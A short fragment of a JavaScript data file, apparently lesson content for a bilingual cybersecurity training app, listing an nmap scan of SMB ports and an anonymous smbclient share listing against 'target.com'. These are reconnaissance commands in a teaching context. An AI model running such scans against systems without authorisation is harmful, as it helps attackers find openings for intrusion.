          { c: 'nmap -p 139,445 target.com', cae: ['smb'] },
          { c: 'smbclient -L //target.com -U anonymous', cae: ['shares'] },
        ],
      },
    ],
    final: { es: 'Ya sabes dónde mirar', en: 'Now you know where to look' },
  },
};
